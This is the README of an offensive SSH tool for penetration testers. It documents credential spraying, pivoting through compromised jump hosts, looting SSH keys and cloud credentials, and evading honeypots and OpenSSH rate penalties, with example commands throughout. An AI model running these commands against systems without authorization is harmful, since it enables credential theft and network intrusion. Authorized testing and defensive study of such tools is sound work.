<p align="center">
  <img src="docs/assets/banner.png" alt="Corsac" width="900">
</p>

<p align="center">
  <strong>Discover. Authenticate. Pivot. Collect.</strong>
</p>

<p align="center">
  <a href="https://github.com/ahmmz/corsac/actions/workflows/build.yml"><img src="https://github.com/ahmmz/corsac/actions/workflows/build.yml/badge.svg" alt="Build"></a>
  <a href="https://github.com/ahmmz/corsac/actions/workflows/test.yml"><img src="https://github.com/ahmmz/corsac/actions/workflows/test.yml/badge.svg" alt="Test"></a>
  <a href="https://github.com/ahmmz/corsac/actions/workflows/codeql.yml"><img src="https://github.com/ahmmz/corsac/actions/workflows/codeql.yml/badge.svg" alt="CodeQL"></a>
  <a href="https://github.com/ahmmz/corsac/releases"><img src="https://img.shields.io/github/v/release/ahmmz/corsac" alt="Release"></a>
  <a href="LICENSE"><img src="https://img.shields.io/badge/license-Apache%202.0-blue.svg" alt="License: Apache 2.0"></a>
</p>

<br>

Corsac is a stateful SSH spraying and post-exploitation CLI for red teams and penetration testers. It scans and fingerprints SSH hosts, sprays passwords and private keys, pivots through compromised jump hosts into internal networks, and pulls files and command output.

All state lives in a local SQLite database inside `.corsac/`, so interrupted scans, sprays, and collection runs pick up where they left off instead of retesting hosts.

<p align="center">
  <a href="#installation">Installation</a> ·
  <a href="#quick-start">Quick start</a> ·
  <a href="#discovery">Discovery</a> ·
  <a href="#credentials">Credentials</a> ·
  <a href="#spraying">Spraying</a> ·
  <a href="#pivoting">Pivoting</a> ·
  <a href="#evidence-collection">Collection</a> ·
  <a href="#shells-and-file-transfers">Shells & transfers</a> ·
  <a href="#reports-and-exports">Reports</a> ·
  <a href="#data-directory">Data directory</a>
</p>

---

## Installation

### Pre-built binaries

Download static release archives for Linux (`amd64`, `arm64`), macOS (`amd64`, `arm64`), and Windows (`amd64`) from [GitHub Releases](https://github.com/ahmmz/corsac/releases). Each release includes `checksums.txt`, Syft SBOMs, and GitHub build-provenance attestations:

```bash
gh attestation verify corsac_<version>_<os>_<arch>.tar.gz --repo ahmmz/corsac
```

### Build from source

Corsac compiles as a single static binary with `CGO_ENABLED=0` (SQLite is compiled in via `modernc.org/sqlite`, so no C toolchain is required). Building from source requires Go 1.27.4 or newer:

```bash
git clone https://github.com/ahmmz/corsac.git
cd corsac
make build
```

Or install directly into `$GOPATH/bin`:

```bash
CGO_ENABLED=0 go install -trimpath .
```

## Quick start

Run Corsac from a dedicated working directory per engagement. On first run, it initializes `.corsac/` in the current directory (override with `--data-dir` or `CORSAC_DATA_DIR`).

```bash
# 1. Probe a subnet for SSH services on ports 22 and 2222
corsac discover scan 10.42.0.0/24 -p 22,2222

# 2. Load passwords and private keys into the workspace
corsac credential import credentials.txt
corsac credential add deploy ./id_ed25519

# 3. Test queued (host, credential) pairs
corsac spray --include 10.42.0.0/24

# 4. Collect host triage artifacts using the highest-privilege login per host
corsac collect

# 5. View confirmed logins and privilege levels
corsac report
```

<p align="center">
  <img src="docs/assets/spray.png" alt="Corsac credential spray output" width="900">
</p>

## Discovery

Discovery populates the `hosts` table with each server's address, SSH protocol banner, host key fingerprint, and honeypot classification.

### Active network scanning

`corsac discover scan` connects to candidate ports, grabs the server banner, and performs an SSH key exchange to capture the host key fingerprint.

```bash
# Scan a CIDR block on default port 22
corsac discover scan 10.42.0.0/24

# Scan multiple ports with exclusions and a custom TCP connect timeout
corsac discover scan 10.42.0.0/24 -p 22,2222 --exclude 10.42.0.1,10.42.0.254 --connect-timeout 2s

# Target expressions: octet ranges and bracketed hostname expansions
corsac discover scan 10.42.0.10-50
corsac discover scan 'web[01-12].corp.internal' 'db[1-3].dc[1-2].corp.internal'

# Read targets from a file or stdin
corsac discover scan --from-file targets.txt
cat targets.txt | corsac discover scan --from-file -

# Re-probe saved hosts in the current scope on their known ports
corsac discover scan
```

During scanning, Corsac classifies SSH honeypots using three checks:

- **`KEXINIT` / HASSH algorithm inspection:** When a server's banner claims `OpenSSH`, Corsac inspects the unencrypted `SSH_MSG_KEXINIT` packet and checks the advertised key-exchange algorithms and ciphers against modern OpenSSH markers (`curve25519-sha256`, `sntrup761x25519-sha512`, `chacha20-poly1305@openssh.com`). Honeypots like Cowrie and Kippo (built on Python Twisted Conch) spoof an `OpenSSH` banner string but advertise Twisted Conch's algorithm set, so Corsac flags them during key exchange without sending a login attempt.
- **Legacy banner signatures:** Servers advertising pre-4.0 `OpenSSH` (`1.x`–`3.x`, common in `ssh-faker`) or deprecated `SSH-1.x` (`SSH-1.99`, `SSH-1.5`) are flagged and automatically tested with a dummy login.
- **Active dummy-login probe (`--honeypot-auth-probe`):** Sends a fake credential during scanning to catch accept-all honeypots that pass banner and `KEXINIT` checks (off by default to avoid triggering an OpenSSH `PerSourcePenalties` auth-failure penalty).

Flagged honeypots are highlighted in `corsac discover list` (or filtered with `--honeypots`) and excluded from credential sprays unless `--honeypots` is set.

### Passive local recon and file mining

Running `corsac discover` with no arguments reads local system sources without sending probe traffic: network interfaces, the ARP cache, the default gateway, `/etc/hosts`, `/etc/hosts.allow`, SSH `known_hosts` and client config files, and local firewall rules. Extracted candidates are saved to `.corsac/temp/recon-targets-<timestamp>.txt` so you can review them before passing the file to `corsac discover scan --from-file`.

To extract IPs and hostnames from existing logs, configuration trees, or collected directories (and optionally probe them immediately with `--active`):

```bash
corsac discover grep /var/log ./collected-configs
corsac discover grep /var/log/auth.log --active -p 22,2222
```

### Inspecting and pruning the host inventory

```bash
corsac discover list
corsac discover list --by-server
corsac discover list --honeypots
corsac discover delete 10.42.0.99:22
corsac discover delete --banner dropbear --dry-run
```

<p align="center">
  <img src="docs/assets/discover.png" alt="Corsac discovered hosts table" width="900">
</p>

## Credentials

Credentials are stored once in `corsac.db` and paired automatically with discovered hosts when you run `corsac spray`.

### Adding individual credentials

`corsac credential add` takes a username and either a password string or a path to an SSH private key file (detected automatically):

```bash
# Password credential
corsac credential add admin 'Winter2026!'

# SSH private key (prompts interactively for a passphrase if encrypted)
corsac credential add deploy ~/.ssh/id_ed25519
corsac credential add admin ~/.ssh/id_rsa --source-host 10.42.0.11 --notes "looted from web01"
```

When importing an encrypted private key, Corsac prompts for the passphrase on the terminal, decrypts and validates the key once, computes its `SHA256:...` public key fingerprint, and stores the normalized PEM in `corsac.db` so spray workers can authenticate without further prompts.

### Bulk and remote import

`corsac credential import` accepts password lists (`user:password` or CSV), key files, directories, globs, stdin (`-`), or remote `[user@]host:path` sources fetched directly over SSH using a stored login:

```bash
# Import user:password pairs from a file or stdin
corsac credential import wordlists/corp-creds.txt
printf 'root:Winter2026!\n' | corsac credential import -

# Recursively import private keys from local directories
corsac credential import ./looted-keys/ --user deploy

# Pull keys and credential files directly from a compromised host over SSH
corsac credential import 10.42.0.11:/root/.ssh --user root

# Inspect candidate key files locally or remotely without importing them
corsac credential inspect ~/.ssh 10.42.0.11:/home/deploy/.ssh
```

### Viewing and deleting credentials

```bash
corsac credential
corsac credential --verbose
corsac credential --type key
corsac credential --user admin --include-secrets
corsac credential --json > credentials.json
corsac credential delete --id 4
```

<p align="center">
  <img src="docs/assets/credentials.png" alt="Corsac stored credentials table" width="900">
</p>

## Spraying

`corsac spray` builds a persistent work queue in `host_creds` by pairing discovered hosts in the active scope against stored credentials. Only untested pairs (or pairs that previously hit a retryable transport error) are queued.

### Queue ordering and stop policy

For each host, Corsac orders queued credentials by privilege likelihood and authentication utility:

1. `root`
2. `admin`, `administrator`, `sysadmin`
3. All other usernames alphabetically
4. Within the same username, passwords are tested before SSH keys (because a valid password also unlocks password-required `sudo`)

When a credential authenticates, Corsac probes the session and saves one of three access levels:

- `exec` (`Shell`): command execution works. Corsac captures the remote hostname, `/etc/os-release`, whether the account is `uid=0` (`Root`), and whether `sudo -n` (`Sudo NOPASSWD`) or passworded `sudo` (`Sudo`) succeeds.
- `tunnel` (`Tunnel`): shell execution is disabled (for example `/bin/false`, `ForceCommand`, or bastion-only accounts), but `direct-tcpip` port forwarding is permitted.
- `auth` (`Auth Only`): authentication succeeded, but both command execution and TCP forwarding were rejected.

By default, a worker stops testing further credentials against a host as soon as it obtains `Root` or `Sudo` access on that host. If an unprivileged login succeeds without sudo, the worker keeps testing remaining credentials in search of a privileged account.

- Pass `--stop-on-first-success` (`-c`) to stop testing a host after the first valid login of any privilege level.
- Pass `--all` (`-a`) to test every queued credential pair, including on hosts where root or sudo access was already found.
- Pass `--retest` to re-verify only the credentials that previously succeeded and refresh their privilege and OS metadata.

### OpenSSH `PerSourcePenalties` and rate control

OpenSSH 9.8+ enables `PerSourcePenalties` by default, blocking a source IP once cumulative auth failures exceed a 15-second penalty threshold. Because `discover scan` triggers a 5-second fake-user penalty while capturing host keys, `corsac spray` waits 16 seconds before sending its first login attempt and shares a per-destination penalty tracker across all workers to pace attempts below the block threshold.

If a server drops connections or triggers a source penalty mid-spray, the worker trips a per-host circuit breaker after 4 consecutive transport errors and leaves the remaining credentials marked untested so the next `corsac spray` run picks them up cleanly.

```bash
# Spray all pending pairs in the local scope (host order is randomized by default)
corsac spray

# Restrict to a subnet or specific account, key fingerprint, source host, or credential ID
corsac spray --include 10.42.0.0/24 --exclude 10.42.0.14:2222
corsac spray --user deploy --key SHA256:9xK2vR
corsac spray --source 10.42.0.11 --cred-id 3,5

# Tune concurrency, per-host delay (default 100ms), and global connection rate
corsac spray --concurrency 5 --delay 1500ms --max-rate 10 --auth-timeout 5s

# Maximum stealth mode (1 worker, 20s per-host delay, 1 conn/s max-rate, random order)
corsac spray --throttle
```

## Pivoting

Every network command (`discover`, `spray`, `collect`, `shell`, `upload`, `download`, `credential import`) accepts `--proxy <host[:port]>` to tunnel connections through an SSH jump host using `direct-tcpip` forwarding. Any host with `Shell` (`exec`) or `Tunnel` (`tunnel`) access can act as a pivot.

### Reusing stored jump host access

When `--proxy` points to a host that already has a valid login in `corsac.db`, Corsac automatically selects the highest-privilege stored credential for that jump host:

```bash
# Scan an internal subnet reachable only through jump01 (10.42.0.14:2222)
corsac discover scan 10.99.0.0/24 --proxy 10.42.0.14:2222

# Spray the newly discovered internal hosts through the same tunnel
corsac spray --proxy 10.42.0.14:2222

# Collect evidence from internal hosts through the jump host
corsac collect --proxy 10.42.0.14:2222
```

For an external bastion that is not in the Corsac database, provide explicit proxy credentials and the bastion's expected host key fingerprint:

```bash
corsac discover scan 10.99.0.0/24 \
  --proxy bastion.example.com:22 \
  --proxy-user ops \
  --proxy-key ~/.ssh/bastion_ed25519 \
  --proxy-fingerprint SHA256:7hC3dF5gJ9kL2mN6pQ8rS1tV4wX0yZ3aB5cD7eF9gH2
```

### Proxy scopes and shared host keys

Every host and credential entry in `corsac.db` is keyed by `(address, proxy_scope)`. Direct connections use scope `local`. Connections made with `--proxy 10.42.0.14:2222` use scope `10.42.0.14:2222`. If two internal networks behind different jump hosts both use `10.99.0.0/24`, their hosts, credential queues, and collected files stay isolated.

Across scopes and interfaces, Corsac also correlates hosts by their SSH host key fingerprint. When multiple IPs present the same host key (for example, a dual-homed server reachable on two subnets, or cloned VM images sharing `/etc/ssh/ssh_host_*_key`), `corsac spray` propagates known credential outcomes across matching fingerprints, and `corsac report --view host-keys` groups them together:

```bash
corsac report --view host-keys
```

<p align="center">
  <img src="docs/assets/host-keys.png" alt="Corsac host key grouping view" width="900">
</p>

## Evidence collection

`corsac collect` runs profile-defined file downloads, directory transfers, and remote recon commands against hosts with confirmed `Shell` (`exec`) access. When multiple credentials work on a host, Corsac selects the highest-privilege account (`Root`, then `Sudo NOPASSWD`, then passworded `sudo`, then unprivileged user).

By default, hosts that already have a saved collection session are skipped so repeated runs only collect from newly compromised hosts.

```bash
# Collect from all uncollected hosts in the local scope using the default profile
corsac collect

# Target a single host or filter with --include / --exclude
corsac collect 10.42.0.13:22
corsac collect --include 10.42.0.0/24 --exclude 10.42.0.12:22

# Re-collect hosts that already have a session, or retry only incomplete hosts
corsac collect --all
corsac collect --failed

# Collect from internal hosts through a pivot
corsac collect --proxy 10.42.0.14:2222
```

### Inspecting and resuming collection sessions

Each host run creates a tracked session in `collection_sessions` and stores every file, directory, and command outcome in `collection_items`. When a session finishes with `partial` or `failed` items (such as permission errors on `/etc/shadow` or a command timeout), inspect it with `collect show` and re-run only the pending or failed items with `collect resume`:

```bash
corsac collect list
corsac collect list --summary
corsac collect show 2
corsac collect resume 2
```

<p align="center">
  <img src="docs/assets/collect-summary.png" alt="Corsac fleet-wide collection summary" width="900">
</p>

<p align="center">
  <img src="docs/assets/collect.png" alt="Corsac collection session detail" width="900">
</p>

### Collection profiles

The built-in `default` profile gathers shell histories, SSH keys and configs (`~/.ssh`, `/home/*/.ssh`), cloud and developer credentials (`~/.aws`, `~/.config`, `~/.git-credentials`), web and mail server configurations, and system state commands (`ip addr`, `ss -tulpn`, `ps aux`, active SSH sessions, SSH agent sockets, `tmux`/`screen` sockets, X11 displays, network shares, and Docker status). Items marked with `required_privilege: sudo` or `required_privilege: root` are automatically skipped when the host's best credential lacks the required privilege.

Custom YAML profiles live in `.corsac/profiles/<name>.yaml`. Ready-to-use templates are available in [profiles/examples/](profiles/README.md):

```bash
# List installed profiles or inspect a profile's targets
corsac collect profiles
corsac collect profiles --name default

# Copy an example profile, validate its YAML schema, and run it
cp profiles/examples/web-server.yaml .corsac/profiles/web-server.yaml
corsac collect profiles validate .corsac/profiles/web-server.yaml
corsac collect --profile web-server
```

See [profiles/README.md](profiles/README.md) for the example catalog and [docs/configuration-reference.md](docs/configuration-reference.md) for the full profile schema.

## Shells and file transfers

### Interactive shell

`corsac shell` opens an interactive PTY session on any host with working shell access, routing through the host's saved `proxy_scope` automatically:

```bash
# List available shell targets or pick one interactively
corsac shell --list
corsac shell

# Connect directly to a host (uses highest-privilege stored credential) or specific user
corsac shell 10.42.0.11
corsac shell admin@10.42.0.11:22
```

<p align="center">
  <img src="docs/assets/shell.png" alt="Corsac available shell targets" width="900">
</p>

When the selected credential has `Sudo NOPASSWD` or passworded `sudo`, `corsac shell` elevates the interactive bash session to `root` automatically on login. It also starts an authenticated local HTTP transfer server bound to `127.0.0.1` and exposes it inside the remote session over an SSH remote port forward with three shell helpers:

- `xlf` lists files staged in `.corsac/upload/` on your operator machine.
- `xdl <file> [dest]` downloads a staged file from `.corsac/upload/` to the remote host (and auto-extracts `.tar.gz` / `.tgz` archives).
- `xul <path> [dest_name]` uploads a file or directory (auto-archived as `.tar.gz`) from the remote host back to `.corsac/collection/<scope>/<host>/manual/`.

### Direct SFTP upload and download

To transfer files or directories from the command line without opening an interactive shell, use `corsac upload` and `corsac download`:

```bash
# Upload a file or directory over SFTP (relative filenames resolve from .corsac/upload/ first)
corsac upload ./linpeas.sh 10.42.0.11:/tmp/linpeas.sh
corsac upload ./tools/ 10.42.0.11:/tmp/tools/ --recursive

# Download a file or directory (defaults to .corsac/collection/<scope>/<host>/manual/)
corsac download 10.42.0.11:/etc/passwd
corsac download 10.42.0.11:/var/log/nginx/ --recursive --output ./nginx-logs --max-size 100
```

## Reports and exports

`corsac report` summarizes confirmed logins and shared host keys from the workspace database. Passwords are redacted by default (`[REDACTED]`), while SSH keys always display their `SHA256:...` fingerprint.

```bash
# Default access table across all scopes
corsac report

# Detailed per-host credential cards or unredacted plaintext passwords
corsac report --verbose
corsac report --include-secrets

# Filter to a single proxy scope or inspect shared host keys
corsac report --proxy-scope 10.42.0.14:2222
corsac report --view host-keys

# Export machine-readable report as JSON
corsac report --json --include-secrets > .corsac/reports/access.json
```

<p align="center">
  <img src="docs/assets/report.png" alt="Corsac access report table" width="900">
</p>

<p align="center">
  <img src="docs/assets/report-verbose.png" alt="Corsac verbose target access cards" width="900">
</p>

To package the SQLite database, collected artifacts, and `.corsac/reports/` directory into a timestamped `.tar.gz` archive for backup or handoff:

```bash
corsac export --name acme-internal --output ./backups
```

The export archive contains `corsac.db` with unredacted credentials and private keys, so handle it as sensitive assessment data.

## Data directory

By default, all workspace state is stored under `.corsac/` with `0700` directory permissions and `0600` file permissions. Set `--data-dir` or `CORSAC_DATA_DIR` to isolate each engagement:

```text
.corsac/
├── corsac.db                 # SQLite database (hosts, credentials, spray queue, collection state)
├── corsac.yaml               # Workspace configuration (concurrency, collection defaults)
├── profiles/                 # Custom YAML collection profiles (<name>.yaml)
├── collection/
│   ├── local/                # Artifacts from directly reachable hosts
│   │   └── 10.42.0.11_22/
│   │       ├── <timestamp>/  # Automated profile collection session (files, directories, commands)
│   │       └── manual/       # Files retrieved via corsac download or xul in corsac shell
│   └── proxy-<sha256>/       # Artifacts from hosts reached through a --proxy scope
├── reports/                  # Saved report outputs included in corsac export
├── upload/                   # Local files staged for xdl in corsac shell or corsac upload
└── temp/                     # Passive recon target lists and default export archives
```

## Documentation

- [CLI Reference](docs/cli-reference.md)
- [Configuration Reference](docs/configuration-reference.md)
- [Collection Profiles Guide](profiles/README.md)
- [Contributing Guide](CONTRIBUTING.md)
- [Security Policy](SECURITY.md)

## License

Apache License 2.0. See [LICENSE](LICENSE).
